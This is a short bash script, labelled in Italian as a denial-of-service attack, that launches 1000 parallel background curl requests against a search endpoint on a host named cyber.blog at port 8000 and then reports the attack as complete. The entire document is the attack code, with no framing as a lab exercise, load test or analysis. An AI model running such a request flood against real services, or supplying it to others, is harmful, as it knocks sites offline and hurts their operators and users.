URL="http://cyber.blog:8000/articles/search?query=test"

for i in {1..1000}
do
  curl -s $URL > /dev/null &
done

wait
echo "Attacco DoS completato"

